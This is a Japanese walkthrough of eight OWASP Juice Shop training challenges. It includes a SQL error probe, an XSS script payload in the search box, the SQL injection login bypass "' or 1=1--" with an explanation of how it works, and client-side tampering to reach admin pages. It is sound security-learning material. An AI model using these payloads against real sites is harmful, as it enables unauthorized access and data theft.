## エクスプロイト手順まとめ

### 1.Score Board
ページソースを表示すると下記がコメントアウトされていることがわかる
```
<!--
<li class="dropdown">
    <a href="#/score-board">Score Board</a>
</li>
-->
```

上記スコアボードページにアクセスすることで達成

### 2.Error Handling
エラー制御が正しく行われていない場合、意図的にエラーとなるような入力をすることで  
バックエンドの情報を取得できることがある  
ログインページにおいて  
メールアドレス：'  
パスワード：[任意の文字列]  
とすることでSQLエラーが発生し、SQLITEを使用していること、テーブル名、カラム名が確認できる
```
{
	"error": {
		"message": "SQLITE_ERROR: unrecognized token: \"4124bc0a9335c27f086f24ba207a4912\"",
		"stack": "Error: SQLITE_ERROR: unrecognized token: \"4124bc0a9335c27f086f24ba207a4912\"",
		"errno": 1,
		"code": "SQLITE_ERROR",
		"sql": "SELECT * FROM Users WHERE email = ''' AND password = '4124bc0a9335c27f086f24ba207a4912'"
	}
}
```

### 3.XSS Tier 1
検索ボックスに下記を入力することでXSSが実行できてしまう
```
<script>alert("XSS1")</script>
```

### 4.Five-Star Feedback
8.Login Adminを実行後、/administrationにアクセス  
カスタマーフィードバックの削除が実行できるので星5のものを削除し達成

### 5.Confidential Document
会社概要ページにアクセスすると  
[しくだらないことにご興味がおありでしたら、弊サイトの退屈な利用規約をご確認ください]  
上記リンクのパスが/ftp/***となっていることがわかる  
上記パスにあるファイルにアクセスすることで達成

### 6.Admin Section
デベロッパーツールを開き、/dist/juice-shop.min.jsの中身を確認すると、
```
"use strict";
e.when("/administration", {
  templateUrl: "views/Administration.html",
  controller: "AdministrationController"
})
```
views/Administration.htmlというパスがあることがわかる
アクセスすることで達成

### 7.Zero Stars
お問い合わせページにアクセスし、コメントに文字列を記入、  
デベロッパーツールを開き、[提出]のhtmlを確認するとdisabeldが確認できる  
disabledを削除し[提出]を押下すると星0でのフィードバックが送信できる

### 8.Login Admin
ログインページより、下記アイパスにてログインを実行する  
メールアドレス：```' or 1=1--```  
パスワード：[任意の文字列] 

下記のようなSQLを発行している場合、
```
SELECT uid FROM account_table WHERE uid='ユーザID' AND pw='パスワード'
```
下記のようなSQLとなり、
```
SELECT uid FROM account_table WHERE uid='' OR 1=1--' AND pw='任意の文字列'
```
SQLが常に真となってしまう

文字列「' OR 1=1--」には、次のような意味がある

```
'： ひとつ前の「'」と対となり、文字列定数を終わらせる
OR 1=1： uidの値に関係なく、検索条件を、真とさせる
--： それ以降の内容をコメントとして無視させる
```